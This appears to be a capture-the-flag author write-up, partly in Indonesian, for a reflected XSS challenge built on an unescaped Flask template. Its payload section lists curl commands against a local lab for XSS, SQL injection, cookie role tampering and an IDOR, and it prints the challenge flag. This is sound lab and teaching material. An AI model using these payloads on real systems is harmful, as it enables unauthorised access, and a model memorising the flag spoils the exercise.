# AUTHOR WRITEUP — Search Me

## Vulnerability
Reflected XSS (Unsanitized Reflection)

## Why it exists
Vuln: render_template_string dengan {{q|safe}}. No escaping. CSP tidak ada. Verify: /search?q=<script>alert(1)</script> → page contains script tag unescaped + flag div. For manual browser test, alert pops.

## How to Reproduce (step-by-step)
1. Buka /search?q=hello lihat refleksi 2. Inject <script>alert(1)</script> 3. Script tereksekusi di browser 4. Saat payload terdeteksi server juga menampilkan flag (untuk verifikasi otomatis); di browser flag terlihat di card

## Example Payload
- Challenge 01: `curl http://localhost:8004/robots.txt` → `curl http://localhost:8004/internal-archive-2024`
- Challenge 02: `curl -c jar http://localhost:8004/login -d "username=guest&password=guest" && curl -b "role=admin; session=guest" http://localhost:8004/admin`
- Challenge 03: `curl -X POST http://localhost:8004/ -d "username=' OR '1'='1' --&password=x"`
- Challenge 04: `curl "http://localhost:8004/search?q=<script>alert(1)</script>"`
- Challenge 05: login lalu `curl -b "user=guest" "http://localhost:8004/profile?id=3"`

Flag: `OWL{r3fl3ct3d_xss_g0t_pwn3d}` di `/app/flag.txt (muncul di /search jika payload mengandung <script>)`

## How to Verify
```bash
docker compose up -d --build
curl http://localhost:8004/
# follow expected solution above, should contain OWL{
docker compose down
```

## Security Notes
- No privileged, no / mount, no docker.sock, non-root user `ctf`.
- Vuln isolated di app layer, bukan host.

